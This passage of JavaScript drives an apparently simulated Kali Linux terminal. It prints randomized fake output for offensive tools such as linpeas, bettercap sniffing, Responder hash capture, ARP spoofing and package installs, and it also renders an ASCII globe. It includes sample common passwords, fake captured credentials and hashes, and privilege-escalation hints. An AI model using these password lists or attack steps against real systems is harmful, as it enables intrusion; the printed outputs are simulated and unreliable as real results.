        if (bin === 'enum4linux' || bin === 'smbclient' || bin === 'crackmapexec' || bin === 'netexec') {
            return `<pre style="color:#7dd3fc;font-size:11.5px;">[${t}] SMB         10.10.1.5       445    DC01             [*] Windows Server 2022 Build 20348 (name:DC01) (domain:LFL.CORP)
[${t}] SMB         10.10.1.5       445    DC01             <span style="color:#34d399;">[+] Sharenames: ADMIN$, C$, IPC$, NETLOGON, SYSVOL, Backups (READ)</span>
[${t}] SMB         10.10.1.5       445    DC01             [+] Users: Administrator, Guest, svc_backup, burak_wyxz</pre>`;
        }

        if (bin === 'linpeas' || bin === 'winpeas' || bin === 'linpeas.sh') {
            return `<pre style="color:#fbbf24;font-size:11.5px;line-height:1.45;">[${t}] linPEAS - Linux local Privilege Escalation Awesome Script (v2026.1) (${full})
══════════════╣ Basic Information
[+] OS: Linux kali 6.8.11-amd64 #1 SMP | Hostname: prod-node-01
[+] Sudo version: 1.9.15p5 | Current User: www-data (uid=33)
══════════════╣ Interesting Files &amp; SUID Binaries
<span style="color:#f87171;">[!] SUID Binary (GTFOBins): -rwsr-xr-x 1 root root /usr/bin/find</span>
<span style="color:#f87171;">[!] Capabilities: /usr/bin/python3.12 = cap_setuid+ep</span>
══════════════╣ Cron Jobs &amp; Writable Scripts
<span style="color:#f87171;">[!] /etc/cron.d/lfl-backup: * * * * * root /opt/scripts/backup_logs.sh (WORLD-WRITABLE!)</span>
══════════════╣ Credentials &amp; Network
[+] Listening Ports: 127.0.0.1:3306 (MySQL), 127.0.0.1:6379 (Redis), 0.0.0.0:80
<span style="color:#34d399;">[+] Found DB Password in /var/www/html/.env -> DB_PASS=Pr0dDb#9912!</span></pre>`;
        }

        if (bin === 'volatility' || bin === 'vol' || bin === 'yara' || bin === 'binwalk' || bin === 'strings') {
            return `<pre style="color:#c084fc;font-size:11.5px;">[${t}] Forensic Analyzer (${bin}) -> Target: memdump_${rand(100,999)}.raw
OFFSET(V)   PID   PPID   ImageFileName       CreateTime
0x8a4f2010  412   4      lsass.exe           ${full}
0x8a5c8840  ${rand(2100,4900)}  1084   <span style="color:#f87171;">powershell.exe</span>      ${full} [SUSPICIOUS RWX THREAD]
<span style="color:#34d399;">[+] Match: rule CobaltStrike_Beacon_x64 (confidence: 98.4%)</span></pre>`;
        }

        if (bin === 'iptables' || bin === 'ufw' || bin === 'fail2ban-client' || bin === 'journalctl') {
            return `<pre style="color:#34d399;font-size:11.5px;">[${t}] Defense Telemetry (${bin}) — Host: SUNNY-FW01
Chain INPUT (policy DROP)
num  pkts bytes target     prot opt source               destination
1    ${rand(120,980)} ${rand(12000,89000)} ACCEPT     tcp  --  0.0.0.0/0            0.0.0.0/0            tcp dpt:443
2     ${rand(12,95)}  ${rand(900,4800)} DROP       tcp  --  185.220.101.${rand(1,254)}      0.0.0.0/0            [SYN-FLOOD BLOCKED]
Status: Active | Banned IPs: ${rand(3, 19)} | Last Check: ${full}</pre>`;
        }

        if (bin === 'ss' || bin === 'netstat' || bin === 'lsof') {
            return `<pre style="color:#a7f3d0;font-size:11.5px;">Netid  State   Recv-Q  Send-Q  Local Address:Port   Peer Address:Port  Process
tcp    LISTEN  0       128     0.0.0.0:22           0.0.0.0:*          users:(("sshd",pid=${rand(400,900)},fd=3))
tcp    LISTEN  0       511     0.0.0.0:80           0.0.0.0:*          users:(("nginx",pid=${rand(1000,1900)},fd=6))
tcp    ESTAB   0       0       192.168.1.105:${rand(41000,59000)}  10.10.1.5:443      users:(("curl",pid=${rand(2000,4900)},fd=5))
<span style="color:#64748b;">Snapshot at ${full}</span></pre>`;
        }

        if (bin === 'curl' || bin === 'wget' || bin === 'http') {
            const url = tokens.find(x => x.startsWith('http')) || 'https://api.internal.corp/health';
            return `<pre style="color:#7dd3fc;font-size:11.5px;">*   Trying 10.10.1.5:443... (${t})
* Connected to ${esc(url)} port 443 (#0)
&gt; HEAD / HTTP/2
&lt; <span style="color:#34d399;">HTTP/2 200 OK</span>
&lt; server: nginx/1.24.0
&lt; date: ${new Date().toUTCString()}
&lt; x-lfl-node: cybershield-${rand(1,9)}
&lt; strict-transport-security: max-age=31536000
* Connection #0 left intact (${rand(11, 48)} ms)</pre>`;
        }

        if (bin === 'dig' || bin === 'nslookup' || bin === 'whois') {
            const domain = tokens.slice(1).find(x => !x.startsWith('-')) || 'target-corp.com';
            return `<pre style="color:#a7f3d0;font-size:11.5px;">; &lt;&lt;&gt;&gt; DiG 9.18.24-Debian &lt;&lt;&gt;&gt; ${esc(domain)}
;; QUESTION SECTION:
;${esc(domain)}.        IN      A

;; ANSWER SECTION:
${esc(domain)}.  ${rand(120,300)}   IN      A       104.21.${rand(10,99)}.${rand(10,200)}

;; Query time: ${rand(4, 24)} msec
;; SERVER: 1.1.1.1#53(1.1.1.1) (UDP)
;; WHEN: ${new Date().toUTCString()}</pre>`;
        }

        if (foundCmd) {
            const cat = (foundCmd.category || '').toLowerCase();
            const badge = foundCmd.badge || 'CLI';
            const pid = rand(1200, 9899);
            const ms = rand(14, 185);
            let liveBody = '';

            if (cat.includes('web') || cat.includes('fuzz') || cat.includes('api')) {
                liveBody = `[${t}] [HTTP/1.1] Target probed -> Status: 200 OK (${ms}ms) | Content-Length: ${rand(840, 4200)}B\n`
                         + `[${t}] [HEADER] X-Powered-By: ASP.NET Core / Nginx | Endpoints checked: ${rand(24, 180)}`;
            } else if (cat.includes('net') || cat.includes('ag') || cat.includes('scan') || cat.includes('trafik')) {
                liveBody = `[${t}] [NET] Interface eth0 (192.168.1.105) -> Peer 10.10.1.5 | RTT: ${rand(1,12)}.${rand(1,9)}ms\n`
                         + `[${t}] [PKT] Sent ${rand(12,64)} frames, Received ${rand(12,64)} ACK/Reply (${ms}ms)`;
            } else if (cat.includes('blue') || cat.includes('soc') || cat.includes('log') || cat.includes('savunma')) {
                liveBody = `[${t}] [SOC-AUDIT] Scanning /var/log/auth.log &amp; systemd journal...\n`
                         + `[${t}] [RULE] 0 critical anomalies | ${rand(2,9)} blocked probes verified (${ms}ms)`;
            } else if (cat.includes('adli') || cat.includes('forensic') || cat.includes('malware') || cat.includes('reverse')) {
                liveBody = `[${t}] [BIN-ANALYZER] SHA256: e3b0c44298fc1c149afbf4c8996fb924... (${rand(128,2048)} KB)\n`
                         + `[${t}] [ELF/PE] EntryPoint: 0x00401${rand(100,999)} | Entropy: 5.${rand(12,89)} | Sections: .text .data .rodata`;
            } else if (cat.includes('win') || cat.includes('ad') || cat.includes('power')) {
                liveBody = `[${t}] [PS-HOST] DC01.LFL.CORP\\burak_wyxz | ProcessId: ${pid}\n`
                         + `[${t}] [RESULT] Object query returned ${rand(3,18)} active entries in ${ms}ms`;
            } else {
                liveBody = `[${t}] [EXEC] Binary '${esc(bin)}' spawned (PID: ${pid}) | Args: '${esc(clean)}'\n`
                         + `[${t}] [STDOUT] ${esc(foundCmd.title)} -> Completed cleanly in ${ms}ms (exit=0)`;
            }

            return `<pre style="color:#cbd5e1;font-family:var(--font-mono);font-size:12px;line-height:1.5;margin:4px 0;"><span style="color:#38bdf8;font-weight:700;">[${esc(badge)}]</span> <span style="color:#94a3b8;">${full} | PID ${pid}</span>
<span style="color:#a7f3d0;">${liveBody}</span>
<span style="color:#34d399;">[+] Process exited cleanly (status=0)</span></pre>`;
        }

        return null;
    }


    // =========================================================================
    // CONTINUOUS UNIQUE LIVE STREAM ENGINE (Runs until Ctrl+C / Stop / off)
    // =========================================================================
    const STREAM_USERS = ['admin', 'm.demir', 'burak_wyxz', 'svc_api', 'finance_01', 'devops', 'k.yilmaz', 'root'];
    const STREAM_PASS = ['Winter2026!', 'P@ssw0rd123', 'LflCorp#99', 'Summer!24', 'Qwerty2026', 'DevSecOps1!', 'Cyber#42'];
    const STREAM_DOMAINS = ['portal.internal.local', 'sso.internal.corp', 'db-prod.internal', 'vault.lfl.local', 'mail.corp.net', 'git.lfl.internal'];
    const STREAM_PATHS = ['/auth/login', '/api/v1/token', '/admin/upload', '/graphql', '/v2/users/export', '/checkout'];
    const STREAM_UA = ['Mozilla/5.0 (Windows NT 10.0)', 'curl/8.5.0', 'okhttp/4.12.0', 'Python-urllib/3.12'];

    function nextUniqueStreamLine(kind, seq) {
        const t = nowTime();
        const ms = pad2(rand(10, 99)) + rand(0, 9);
        const srcIp = '192.168.1.' + rand(11, 98);
        const dstIp = pick(['10.10.1.5', '10.10.1.12', '104.21.' + rand(10, 99) + '.' + rand(10, 200), '192.168.1.1', '172.16.0.' + rand(5, 40)]);
        const sport = rand(38000, 62999);
        const dport = pick([21, 22, 53, 80, 443, 445, 3306, 6379, 8080]);

        if (kind === 'bettercap-sniff') {
            const roll = seq % 6;
            if (roll === 0) return `[${t}] [net.sniff.dns] ${srcIp} -&gt; 192.168.1.1 : A? ${pick(STREAM_DOMAINS)} (TTL=${rand(60,300)} | ${rand(1,6)}ms)`;
            if (roll === 1) return `[${t}] [net.sniff.http] <span style="color:#fbbf24;">POST http://${pick(STREAM_DOMAINS)}${pick(STREAM_PATHS)}</span> <span style="color:#34d399;">[CRED: ${pick(STREAM_USERS)}:${pick(STREAM_PASS)}]</span>`;
            if (roll === 2) return `[${t}] [net.sniff.cookie] <span style="color:#f43f5e;">${srcIp} Cookie: JSESSIONID=eyJ0eXAiOiJKV1QifQ.${rand(100000,999999)}.${pick(['adm','usr','sec'])}</span>`;
            if (roll === 3) return `[${t}] [net.sniff.tls] ${srcIp}:${sport} &lt;-&gt; ${dstIp}:443 [TLS 1.3 SNI=${pick(STREAM_DOMAINS)} | JA3=771,4865-4866 | ${rand(220,1460)}B]`;
            if (roll === 4) return `[${t}] [net.sniff.jwt] <span style="color:#c084fc;">Authorization: Bearer eyJhbGciOiJIUzI1NiJ9.sub_${pick(STREAM_USERS)}.sig_${rand(1000,9999)}</span>`;
            return `[${t}] [net.sniff.ftp] ${srcIp}:${sport} -&gt; ${dstIp}:21 [USER ${pick(STREAM_USERS)} | PASS ${pick(STREAM_PASS)}]`;
        }
        if (kind === 'bettercap-arp' || kind === 'arpspoof') {
            return `[${t}] [arp.spoof] ${srcIp} (${randMac()}) &lt;--&gt; 192.168.1.1 | forged reply #${seq} (${rand(18,52)} pkt/s | MITM bridge OK)`;
        }
        if (kind === 'bettercap-wifi' || kind === 'airodump') {
            return `[${t}] [wifi.frame] BSSID=${randMac()} ESSID=${pick(['LFL_CORP_5G','Guest_Net','Arasaka_Lab','hidden_ap'])} CH=${pick([1,6,11,36,44])} RSSI=-${rand(36,82)}dBm Beacons=${seq * rand(4,9)} Data=${rand(2,44)}`;
        }
        if (kind === 'tshark' || kind === 'tcpdump') {
            const flag = pick(['[SYN]', '[SYN, ACK]', '[ACK]', '[PSH, ACK]', '[FIN, ACK]', '[RST]']);
            const proto = pick(['TCP', 'TLSv1.3', 'HTTP/2', 'DNS', 'SSHv2', 'SMB2']);
            return `  ${String(seq).padStart(3,' ')} ${t}.${ms} ${srcIp.padEnd(14,' ')} → ${dstIp.padEnd(15,' ')} ${proto.padEnd(7,' ')} ${rand(64,1460)} ${sport} → ${dport} ${flag} Seq=${seq*64} Ack=${seq*32+1} Win=${pick([64240,32120,65535])}`;
        }
        if (kind === 'hping3') {
            return `[${t}] len=46 ip=${dstIp} ttl=64 DF id=${rand(10000,65000)} sport=${dport} flags=SA seq=${seq} win=64240 rtt=${rand(1,5)}.${rand(1,9)} ms`;
        }
        if (kind === 'responder') {
            return `[${t}] [LLMNR/NBT-NS] ${srcIp} queried \\\\${pick(['fileserver01','backup-nas','dc01','payroll'])} -&gt; <span style="color:#34d399;">NTLMv2 Hash: ${pick(STREAM_USERS)}::LFL:${rand(1000,9999)}aabbccdd:${rand(100000,999999)}...</span>`;
        }
        if (kind === 'ping') {
            return `64 bytes from ${dstIp}: icmp_seq=${seq} ttl=64 time=${rand(1,14)}.${rand(10,99)} ms`;
        }
        return `[${t}] [live] tick #${seq} | ${srcIp}:${sport} -&gt; ${dstIp}:${dport} (${rand(120,980)} B/s)`;
    }

    // 96x30 High-Detail Multi-Continent Equirectangular Map
    // N=North America, S=South America, P=Poles/Greenland, E=Europe, F=Africa, A=Asia, O=Oceania, .=Ocean
    const WORLD_MAP = [
        "............................PPPPPPPPPP..........................................................",
        "........NNNNNNNNNNNNN......PPPPPPPPPPPPPP..........EEEEEEEE....AAAAAAAAAAAAAAAAAAAAAAAA.........",
        "......NNNNNNNNNNNNNNNNN....PPPPPPPPPPPPPP.......EEEEEEEEEEEEEEAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA..",
        ".....NNNNNNNNNNNNNNNNNNN....PPPPPPPPPPPP......EEEEEEEEEEEEEEEEAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA",
        "......NNNNNNNNNNNNNNNNNN.....PPPPPPPPPP......EEEEEEEEEEEEEEEEEEAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA.",
        "........NNNNNNNNNNNNNNN........PPPPPP.......EEEEEEEEEEEEEEEEEEEAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA..",
        ".........NNNNNNNNNNNNN.....................EEEEEEEEEEEEEEEEEEEEAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA...",
        "..........NNNNNNNNNNN.......................EEEEEEEEEEEEEEEEEEAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA....",
        "...........NNNNNNNNNN........................EEEEEEEEEEEEEEEEAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA.....",
        "............NNNNNNNN..........................EEEEEEEEEEEEEEEAAAAAAAAAAAAAAAAAAAAAAAAAAAAA..A...",
        ".............NNNNNN............................EEEEEEEEEEEEEAAAAAAAAAAAAAAAAAAAAAAAAAAAAA...A...",
        "..............NNNNN.............................EEEEEEEEEEEAAAAAAAAAAAAAAAAAAAAAAAAAAAAA........",
        "...............NNNN..NN..........................EEEEEEE...AAAAAAAAAAAAAAAAAAAAAAAAAAAA.........",
        "................NNN.............................FFFFFFF...AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA......",
        ".................NNN.N.........................FFFFFFFFF.AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA.......",
        "..................NN..........................FFFFFFFFFFFAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA.......",
        "...................SSSS......................FFFFFFFFFFFFFAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA........",
        "..................SSSSSSS...................FFFFFFFFFFFFFFFAAAAAAAAA..AAAAAAAAA..AAAAAAA........",
        ".................SSSSSSSSSS.................FFFFFFFFFFFFFFFFAAAAAAA....AAAAAAA....AAAAA.........",
        ".................SSSSSSSSSSSS................FFFFFFFFFFFFFFF.AAAAAA.....AAAAA......AA...........",
        "..................SSSSSSSSSSSS................FFFFFFFFFFFFF..AAAAA.......AAA....................",
        "...................SSSSSSSSSSS..................FFFFFFFFFF....AAA.........A......OOO............",
        "....................SSSSSSSSSS...................FFFFFFFF..F.....................OOOOO..........",
        ".....................SSSSSSSS....................FFFFFFF...F....................OOOOOOO.........",
        ".....................SSSSSSS......................FFFFFF........................OOOOOOO.........",
        "......................SSSSS........................FFFF..........................OOOOO..........",
        "......................SSSS.........................FFF..........................................",
        ".......................SSS......................................................................",
        ".......................SS.......................................................................",
        "...........PPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPP............"
    ];

    const CONTINENT_PALETTE = {
        N: ['#ecfdf5', '#34d399', '#10b981', '#065f46'], // N. America: Emerald
        S: ['#fef9c3', '#fbbf24', '#d97706', '#78350f'], // S. America: Gold/Amber
        E: ['#f3e8ff', '#c084fc', '#9333ea', '#581c87'], // Europe: Neon Purple
        F: ['#ffedd5', '#fb923c', '#ea580c', '#7c2d12'], // Africa: Cyber Orange
        A: ['#ffe4e6', '#f43f5e', '#e11d48', '#881337'], // Asia: Arasaka Crimson
        O: ['#ecfccb', '#a3e635', '#65a30d', '#365314'], // Oceania: Electric Lime
        P: ['#ffffff', '#e0f2fe', '#7dd3fc', '#1e3a5f']  // Poles/Greenland: Ice
    };

    function getContinentCode(lat, lon) {
        const row = Math.max(0, Math.min(29, Math.floor(((90 - lat) / 180) * 30)));
        const col = Math.max(0, Math.min(95, Math.floor(((lon + 180) / 360) * 96)));
        return WORLD_MAP[row][col] || '.';
    }

    function renderBinaryGlobeFrame(phase) {
        // Larger High-Detail 3D Oblate Spheroid (wider equator, flattened poles)
        const Rx = 16.8, Ry = 13.2, Rz = 15.0;
        const tilt = 0.41; // 23.5 deg axial tilt
        const cosT = Math.cos(tilt), sinT = Math.sin(tilt);
        const rows = 29, cols = 85;
        const halfR = 14, halfC = 42;
        const grid = [];

        for (let y = -halfR; y <= halfR; y++) {
            const row = [];
            for (let x = -halfC; x <= halfC; x++) {
                row.push({ ch: ' ', z: -999 });
            }
            grid.push(row);
        }

        const bitTick = Math.floor(phase * 3.5);

        for (let y = -halfR; y <= halfR; y++) {
            for (let x = -halfC; x <= halfC; x++) {
                const sx = x / 2.25;
                const sy = y;
                const ellip = (sx * sx) / (Rx * Rx) + (sy * sy) / (Ry * Ry);
                if (ellip <= 1.0) {
                    const sz = Rz * Math.sqrt(1.0 - ellip);
                    const nx = sx / Rx, ny = sy / Ry, nz = sz / Rz;

                    const ty = ny * cosT - nz * sinT;
                    const tz = ny * sinT + nz * cosT;

                    const lat = -Math.asin(Math.max(-1, Math.min(1, ty))) * (180 / Math.PI);
                    let lon = (Math.atan2(nx, tz) + phase) * (180 / Math.PI);
                    lon = ((lon + 540) % 360) - 180;

                    const code = getContinentCode(lat, lon);
                    const light = nx * 0.46 - ny * 0.36 + nz * 0.80;
                    const rim = 1.0 - nz;
                    const bit = ((Math.floor(lat * 0.4) + Math.floor(lon * 0.4) + bitTick) & 1) ? '1' : '0';

                    let html = '';
                    if (rim > 0.78) {
                        html = `<span style="color:#67e8f9;text-shadow:0 0 6px #06b6d4;">${bit}</span>`;
                    } else if (code !== '.') {
                        const pal = CONTINENT_PALETTE[code] || CONTINENT_PALETTE.N;
                        if (light > 0.70) html = `<span style="color:${pal[0]};font-weight:900;text-shadow:0 0 7px ${pal[1]};">${bit}</span>`;
                        else if (light > 0.32) html = `<span style="color:${pal[1]};font-weight:800;">${bit}</span>`;
                        else if (light > -0.04) html = `<span style="color:${pal[2]};font-weight:700;">${bit}</span>`;
                        else html = `<span style="color:${pal[3]};">${bit}</span>`;
                    } else {
                        // Deep ocean 0s and subtle 1s
                        if (light > 0.65) html = '<span style="color:#38bdf8;">0</span>';
                        else if (light > 0.25) html = '<span style="color:#0369a1;">0</span>';
                        else if (light > -0.10) html = '<span style="color:#1e3a5f;">0</span>';
                        else html = '<span style="color:#0f172a;">0</span>';
                    }
                    grid[y + halfR][x + halfC] = { ch: html, z: sz };
                }
            }
        }

        // 3D Z-Buffered Orbiting Cyber Ring & Satellites
        const ringRx = 20.4, ringRz = 18.8;
        for (let i = 0; i < 48; i++) {
            const ang = (i / 48) * Math.PI * 2 + phase * 1.35;
            const rx = Math.cos(ang) * ringRx * 2.25;
            const rz = Math.sin(ang) * ringRz;
            const ry = Math.sin(ang) * 4.5 + Math.cos(ang) * 2.1;
            const gx = Math.round(rx) + halfC;
            const gy = Math.round(ry) + halfR;
            if (gy >= 0 && gy < rows && gx >= 0 && gx < cols) {
                if (rz > grid[gy][gx].z) {
                    const isSat = (i % 12 === 0);
                    grid[gy][gx] = {
                        ch: isSat
                            ? '<span style="color:#fde047;font-weight:900;text-shadow:0 0 8px #f59e0b;">◈</span>'
                            : `<span style="color:#c084fc;opacity:0.9;">${i % 2}</span>`,
                        z: rz
                    };
                }
            }
        }

        let out = '';
        for (let r = 0; r < rows; r++) {
            out += grid[r].map(c => c.ch).join('') + '\n';
        }
        const deg = Math.round(((phase * 180) / Math.PI) % 360);
        out += `<span style="color:#fbbf24;font-weight:800;">[🌍 LFL 3D MULTI-COLOR BINARY EARTH] 85x29 | TILT: 23.5° | ROT: ${deg}° | Durdur: Ctrl+C</span>`;
        return out;
    }

    function startSpinWorld(containerEl, scrollEl, onDone) {
        stopLiveStream();
        state.activeStreamKind = 'spinworld';
        state.activeStreamEl = containerEl;
        state.activeStreamCount = 0;
        state.activeStreamOnStop = onDone || null;

        const stopBtn = document.getElementById('btn-term-stop-stream');
        if (stopBtn) stopBtn.style.display = 'inline-flex';

        const pre = document.createElement('pre');
        pre.style.cssText = 'font-family:var(--font-mono);font-size:11px;line-height:1.12;margin:6px 0;overflow-x:auto;background:radial-gradient(circle at 50% 50%, rgba(16,185,129,0.08), transparent 70%);padding:6px;border-radius:8px;';
        containerEl.appendChild(pre);

        let phase = 0;
        const draw = () => {
            state.activeStreamCount++;
            pre.innerHTML = renderBinaryGlobeFrame(phase);
            phase += 0.12;
            if (scrollEl && state.activeStreamCount === 1) scrollEl.scrollTop = scrollEl.scrollHeight;
        };
        draw();
        state.activeStreamTimer = setInterval(draw, 65);
    }

    function stopLiveStream(reasonText) {
        if (!state.activeStreamTimer && !state.activeAptTimer) return false;
        if (state.activeStreamTimer) { clearInterval(state.activeStreamTimer); state.activeStreamTimer = null; }
        if (state.activeAptTimer) { clearTimeout(state.activeAptTimer); state.activeAptTimer = null; }
        if (state.activeStreamEl) {
            const summary = document.createElement('div');
            summary.style.cssText = 'color:#fbbf24;font-size:11.5px;margin-top:4px;';
            summary.textContent = reasonText || `^C\n${state.activeStreamCount} packets/events captured`;
            state.activeStreamEl.appendChild(summary);
        }
        if (typeof state.activeStreamOnStop === 'function') {
            state.activeStreamOnStop();
        }
        state.activeStreamEl = null;
        state.activeStreamKind = null;
        state.activeStreamOnStop = null;
        const stopBtn = document.getElementById('btn-term-stop-stream');
        if (stopBtn) stopBtn.style.display = 'none';
        return true;
    }

    function startLiveStream(kind, containerEl, scrollEl, onDone) {
        stopLiveStream();
        state.activeStreamKind = kind;
        state.activeStreamEl = containerEl;
        state.activeStreamCount = 0;
        state.activeStreamOnStop = onDone || null;

        const stopBtn = document.getElementById('btn-term-stop-stream');
        if (stopBtn) stopBtn.style.display = 'inline-flex';

        const pre = document.createElement('pre');
        pre.style.cssText = 'color:#7dd3fc;font-size:11.5px;line-height:1.45;margin:4px 0;white-space:pre-wrap;';
        containerEl.appendChild(pre);

        const pushTick = () => {
            state.activeStreamCount++;
            const line = nextUniqueStreamLine(kind, state.activeStreamCount);
            pre.innerHTML += (state.activeStreamCount > 1 ? '\n' : '') + line;
            if (state.activeStreamCount > 80) {
                const parts = pre.innerHTML.split('\n');
                pre.innerHTML = parts.slice(-80).join('\n');
            }
            if (scrollEl) scrollEl.scrollTop = scrollEl.scrollHeight;
            if (typeof state.activeStreamOnStop === 'function') state.activeStreamOnStop();
        };

        pushTick();
        state.activeStreamTimer = setInterval(pushTick, 720);
    }

    const TERM_COLOR_MAP = {
        default: { hex: '', label: 'Varsayılan Siber Karma' },
        green: { hex: '#34d399', label: 'Matrix Yeşili' },
        cyan: { hex: '#38bdf8', label: 'Siber Neon Mavi' },
        amber: { hex: '#fbbf24', label: 'Hacker Kehribar (Amber)' },
        purple: { hex: '#c084fc', label: 'Synthwave Mor' },
        red: { hex: '#f87171', label: 'Arasaka Kırmızı' },
        white: { hex: '#e2e8f0', label: 'Klasik Beyaz' }
    };

    function setTermColor(colorKey) {
        const key = TERM_COLOR_MAP[colorKey] ? colorKey : 'default';
        try { localStorage.setItem('lfl_term_text_color', key); } catch (e) {}
        const body = document.getElementById('kali-terminal-body');
        const input = document.getElementById('kali-terminal-input');
        let styleTag = document.getElementById('lfl-term-color-style');
        if (!styleTag && document.head) {
            styleTag = document.createElement('style');
            styleTag.id = 'lfl-term-color-style';
            document.head.appendChild(styleTag);
        }
        const hex = TERM_COLOR_MAP[key].hex;
        if (styleTag) {
            styleTag.textContent = hex
                ? `#kali-terminal-body .kali-output-block, #kali-terminal-body .kali-output-block pre, #kali-terminal-body .kali-output-block span, #kali-terminal-body .kali-executed-text, #kali-terminal-input { color: ${hex} !important; }`
                : '';
        }
        if (body) body.dataset.termColor = key;
        if (input && hex) input.style.color = hex;
        else if (input) input.style.color = '';

        document.querySelectorAll('.term-color-dot').forEach(dot => {
            const isAct = dot.getAttribute('data-term-color') === key;
            dot.style.outline = isAct ? '2px solid #fff' : 'none';
            dot.style.transform = isAct ? 'scale(1.18)' : 'scale(1)';
        });
        return TERM_COLOR_MAP[key];
    }

    function setTermMode(mode) {
        state.termMode = (mode === 'expert') ? 'expert' : 'basic';
        try { localStorage.setItem('lfl_term_mode', state.termMode); } catch (e) {}
        const bBasic = document.getElementById('btn-term-mode-basic');
        const bExp = document.getElementById('btn-term-mode-expert');
        if (bBasic && bExp) {
            if (state.termMode === 'basic') {
                bBasic.style.background = 'rgba(16,185,129,0.25)';
                bBasic.style.color = '#34d399';
                bExp.style.background = 'transparent';
                bExp.style.color = '#94a3b8';
            } else {
                bExp.style.background = 'rgba(239,68,68,0.25)';
                bExp.style.color = '#fca5a5';
                bBasic.style.background = 'transparent';
                bBasic.style.color = '#94a3b8';
            }
        }
    }

    function expandPkgAliases(list) {
        const out = new Set(list);
        if (out.has('metasploit') || out.has('metasploit-framework')) { out.add('msfconsole'); out.add('msfvenom'); }
        if (out.has('aircrack-ng')) { out.add('airmon-ng'); out.add('airodump-ng'); out.add('aireplay-ng'); }
        if (out.has('wireshark')) { out.add('tshark'); }
        if (out.has('netcat')) { out.add('nc'); out.add('ncat'); }
        return Array.from(out);
    }

    function runAnimatedAptInstall(pkgs, outputBox, scrollEl, onDone) {
        const expanded = expandPkgAliases(pkgs);
        expanded.forEach(p => {
            if (!state.installedPkgs.includes(p)) state.installedPkgs.push(p);
        });
        saveInstalled(state.installedPkgs);
        const mb = (pkgs.length * 6.4 + 4.2).toFixed(1);
        const diskMb = (pkgs.length * 18.7 + 12.6).toFixed(1);
        const pkgListStr = pkgs.join(' ');
        const mainPkg = pkgs[0];

        const pre = document.createElement('pre');
        pre.style.cssText = 'color:#7dd3fc;font-size:11.5px;line-height:1.45;margin:4px 0;white-space:pre-wrap;';
        const barDiv = document.createElement('div');
        barDiv.style.cssText = 'color:#34d399;font-family:var(--font-mono);font-size:12px;font-weight:800;margin:6px 0;';
        outputBox.appendChild(pre);
        outputBox.appendChild(barDiv);

        const steps = [
            `[APT-GET] Connecting to http.kali.org (192.99.200.113:80)...`,
            `Get:1 http://http.kali.org/kali kali-rolling/main amd64 libpcap0.8 amd64 1.10.4-4 [158 kB]`,
            `Get:2 http://http.kali.org/kali kali-rolling/main amd64 libssl3t64 amd64 3.2.2-1 [2,140 kB]`,
            `Get:3 http://http.kali.org/kali kali-rolling/main amd64 libnet1 amd64 1.1.6+dfsg-3.2 [62.4 kB]`,
            `Get:4 http://http.kali.org/kali kali-rolling/main amd64 libpcre2-8-0 amd64 10.42-4 [264 kB]`,
            `Get:5 http://http.kali.org/kali kali-rolling/main amd64 liblua5.4-0 amd64 5.4.6-3 [142 kB]`,
            `Get:6 http://http.kali.org/kali kali-rolling/main amd64 zlib1g-dev amd64 1:1.3.dfsg-3 [918 kB]`,
            `Get:7 http://http.kali.org/kali kali-rolling/main amd64 python3-cryptography amd64 42.0.5 [812 kB]`,
            `Get:8 http://http.kali.org/kali kali-rolling/main amd64 kali-archive-keyring all 2026.1 [18.4 kB]`,
            `Get:9 http://http.kali.org/kali kali-rolling/main amd64 ${esc(mainPkg)} amd64 2026.1-kali1 [${mb} MB]`,
            pkgs.length > 1 ? `Get:10 http://http.kali.org/kali kali-rolling/main amd64 ${esc(pkgs.slice(1).join(' '))} [8.9 MB]` : `Get:10 http://http.kali.org/kali kali-rolling/main amd64 kali-wordlists-core all [3.1 MB]`,
            `Fetched ${mb} MB in ${rand(8, 14)}s (${rand(3200, 6800)} kB/s)`,
            `[SHA256] Verifying archive checksums for ${esc(mainPkg)} ...`,
            `[GPG] Signature OK: Kali Linux Archive Automatic Signing Key (2026)`,
            `Preconfiguring packages ...`,
            `Scanning local ELF/shared library dependencies (ldd) ...`,
            `(Reading database ... ${rand(380000, 425000)} files and directories currently installed.)`,
            `Selecting previously unselected package libpcap0.8:amd64.`,
            `Preparing to unpack .../0-libpcap0.8_1.10.4-4_amd64.deb ...`,
            `Unpacking libpcap0.8:amd64 (1.10.4-4) ...`,
            `Selecting previously unselected package libssl3t64:amd64.`,
            `Preparing to unpack .../1-libssl3t64_3.2.2-1_amd64.deb ...`,
            `Unpacking libssl3t64:amd64 (3.2.2-1) ...`,
            `Selecting previously unselected package libnet1:amd64.`,
            `Preparing to unpack .../2-libnet1_1.1.6_amd64.deb ...`,
            `Unpacking libnet1:amd64 (1.1.6+dfsg-3.2) ...`,
            `Selecting previously unselected package liblua5.4-0:amd64.`,
            `Unpacking liblua5.4-0:amd64 (5.4.6-3) ...`,
            `Selecting previously unselected package ${esc(mainPkg)}...`,
            `Preparing to unpack .../5-${esc(mainPkg)}_2026.1-kali1_amd64.deb ...`,
            `Unpacking ${esc(pkgListStr)} (2026.1-kali1) ...`,
            `Extracting /usr/bin/${esc(mainPkg)} &amp; /usr/share/${esc(mainPkg)}/ ...`,
            `Setting up libpcap0.8:amd64 (1.10.4-4) ...`,
            `Setting up libssl3t64:amd64 (3.2.2-1) ...`,
            `Setting up libnet1:amd64 (1.1.6+dfsg-3.2) ...`,
            `Setting up liblua5.4-0:amd64 (5.4.6-3) ...`,
            `Setting up ${esc(pkgListStr)} (2026.1-kali1) ...`,
            `Configuring raw-socket capabilities (setcap cap_net_raw,cap_net_admin=eip /usr/bin/${esc(mainPkg)}) ...`,
            `Updating /usr/share/${esc(mainPkg)}/signatures &amp; exploit-db cache ...`,
            `Compiling local bytecode &amp; runtime lookup tables ...`,
            `Processing triggers for libc-bin (2.38-14) ...`,
            `Processing triggers for systemd (255.4-1) ...`,
